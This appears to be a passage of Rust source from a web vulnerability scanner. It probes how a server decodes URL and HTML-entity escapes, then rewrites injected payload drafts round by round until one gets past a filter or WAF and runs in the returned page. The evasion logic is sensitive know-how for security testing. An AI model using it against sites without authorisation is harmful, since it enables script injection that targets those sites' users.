    /// it. If the filter refuses samples, those that are encoded do not tell.
    pub(super) async fn decodes_behind_filter(
        &self,
        param: &Param,
        proof: &mut ShapeProof,
        state: &mut ParamScanState,
        waf_streak: &AtomicU32,
    ) -> bool {
        if !state.lost_any {
            return false;
        }
        if let Some(gets_out) = state.encoded_gets_out {
            return gets_out;
        }
        if state.decodes.is_none() {
            let asking = Asking::new(param, state, waf_streak);
            state.decodes = Some(self.ask_for_decoding(&asking).await);
        }
        let gets_out = match state.decodes.flatten() {
            None | Some(Decodes::Nothing) => false,
            Some(by) => {
                let spell = |text: &str| by.spell(text);
                self.gets_out_as(param, spell, proof, state, waf_streak)
                    .await
            }
        };
        state.encoded_gets_out = Some(gets_out);
        gets_out
    }

    /// What the server decodes in a harmless value. `None` if that does not come back.
    async fn ask_for_decoding(&self, asking: &Asking<'_>) -> Option<Decodes> {
        let param = asking.param;
        // A query keeps the escapes of a payload.
        let percent = match block_learner::percent_passes_through(param) {
            true => "%25",
            false => "%",
        };
        // A filter that refuses a `&` takes no reference, whatever it would make of one. One
        // that refuses escapes takes neither, but maybe a letter.
        let mut page = String::new();
        let (open, close) = marks(None, self.target.session.shows_others());
        for (percent, spelled) in [(percent, "5A.&#90;"), (percent, "5A"), ("", "5A.")] {
            let question = format!("{open}{percent}{spelled}{close}");
            page = self.page_that_takes(asking, &question).await;
            if !shown_in(&page, (&open, &close)).is_empty() {
                break;
            }
        }
        let copies = shown_in(&page, (&open, &close));
        crate::dbg_log!("param {}: the server makes {copies:?} of it", param.name);
        let is_decoded = |i: usize| {
            let mut parts = copies.iter().filter_map(|copy| copy.split('.').nth(i));
            parts.any(|part| part == "Z")
        };
        match copies.is_empty() {
            true => None,
            // A plain escape may have been decoded by the web server, so this comes first.
            false if is_decoded(1) => Some(Decodes::Entities),
            false if is_decoded(0) => Some(Decodes::Url(percent)),
            false => Some(Decodes::Nothing),
        }
    }

    /// `draft`, rewritten until the page has what is wanted.
    async fn draft(&self, asking: &Asking<'_>, mut draft: Draft) -> End {
        let param = asking.param;
        for _ in 0..ROUNDS {
            if self.cancelled() || asking.is_done.load(Ordering::Relaxed) {
                return End::Unknown;
            }
            let Some((left, sent)) = draft.write() else {
                return End::NoWay;
            };
            let room = match draft.bare {
                true => Some(0),
                false => draft.limit.map(|chars| chars.saturating_sub(sent.len())),
            };
            let (open, close) = marks(room, self.target.session.shows_others());
            let marks = (open.as_str(), close.as_str());
            let question = format!("{}{sent}{}", marks.0, marks.1);
            let page = self.page_that_takes(asking, &question).await;
            let is_marked = !marks.0.is_empty();
            let copies = match is_marked {
                true => shown_in(&page, marks),
                false => page.matches(&left).take(1).collect(),
            };
            crate::dbg_log!("param {}: {sent:?} becomes {copies:?}", param.name);
            if copies.iter().any(|copy| copy != &copies[0]) {
                asking.copies_differ.store(true, Ordering::Relaxed);
            }
            // An SVG script reads references, so there a quote is one in any spelling.
            if matches!(draft.way, Way::Code(..))
                && !draft.bait.is_empty()
                && let Some(at) = page.to_ascii_lowercase().find(marks.0)
                && svg_is_open(&page.as_bytes()[..at], false)
            {
                return End::Unknown;
            }
            if let Some(left) = draft.arrived_without_end_tag(&left, &copies)
                && let Ok(verdict) = Box::pin(self.prove(asking, &sent, &left)).await
                && (left.contains(class_marker()) || !self.has_its_own(asking, &left).await)
            {
                crate::dbg_log!("param {}: {sent:?} runs as {left:?}", param.name);
                asking.is_done.store(true, Ordering::Relaxed);
                return End::Runs {
                    sent: Payload::new(sent),
                    left,
                    verdict: Box::new(verdict),
                };
            }
            let wanted = format!("{}{left}", draft.bait);
            let in_attribute = is_marked && is_in_attribute(&page, marks.0);
            if let Some(left) = draft.arrived(&left, &copies, in_attribute) {
                let (sent, verdict) =
                    Box::pin(self.prove_draft(asking, &mut draft, &sent, &left)).await;
                match verdict {
                    // One without a mark of its own may have been in the page before.
                    Ok(_)
                        if !left.contains(class_marker())
                            && self.has_its_own(asking, &left).await =>
                    {
                        return End::Unknown;
                    }
                    Ok(verdict) => {
                        crate::dbg_log!("param {}: {sent:?} runs as {left:?}", param.name);
                        asking.is_done.store(true, Ordering::Relaxed);
                        return End::Runs {
                            sent: Payload::new(sent),
                            left,
                            verdict: Box::new(verdict),
                        };
                    }
                    Err(true) if draft.link => {}
                    // It is whole where it does nothing. The place that it is for lost some.
                    Err(true)
                        if copies
                            .iter()
                            .find(|copy| copy.len() < wanted.len())
                            .is_some_and(|copy| draft.learn(&left, copy)) =>
                    {
                        continue;
                    }
                    Err(true) if draft.change() || draft.take_link() => continue,
                    Err(true) => {
                        return match draft.way {
                            // Other code may.
                            Way::Code(..) => End::Unknown,
                            _ => End::NoWay,
                        };
                    }
                    Err(false) => {}
                }
            }
            // One that is whole stands where it does nothing, and tells nothing of the filter.
            let mut copies = copies;
            copies.sort_by_cached_key(|copy| match changes(&wanted, copy).len() {
                0 => usize::MAX,
                changes => changes,
            });
            let mut learns =
                |copy: &str| !draft.is_refused(&left, copy, param) && draft.learn(&left, copy);
            if copies.iter().any(|copy| learns(copy)) {
                continue;
            }
            let decodes = match is_marked {
                true => {
                    let ask = || self.ask_for_decoding(asking);
                    *asking.decodes.get_or_init(ask).await
                }
                false => Some(Decodes::Nothing),
            };
            match decodes {
                None => return End::Unknown,
                // One that takes a sign out may do so after it has looked.
                Some(Decodes::Nothing)
                    if copies.is_empty()
                        && is_marked
                        && !asking.is_searched
                        && removed_sign(param).is_none() =>
                {
                    return End::Refused(Box::new(draft));
                }
                Some(decodes) if draft.refuse(removed_sign(param), decodes) => {}
                _ => break,
            }
        }
        End::NoWay
    }
}

/// A sign that the filter of `param` always takes out.
fn removed_sign(param: &Param) -> Option<char> {
    let filter = param.filter.as_ref()?;
    ['"', '\'', '`', '(', '<', '>', ';', '{']
        .into_iter()
        .find(|sign| filter.blocked.contains(sign))
}

#[cfg(test)]
mod tests;
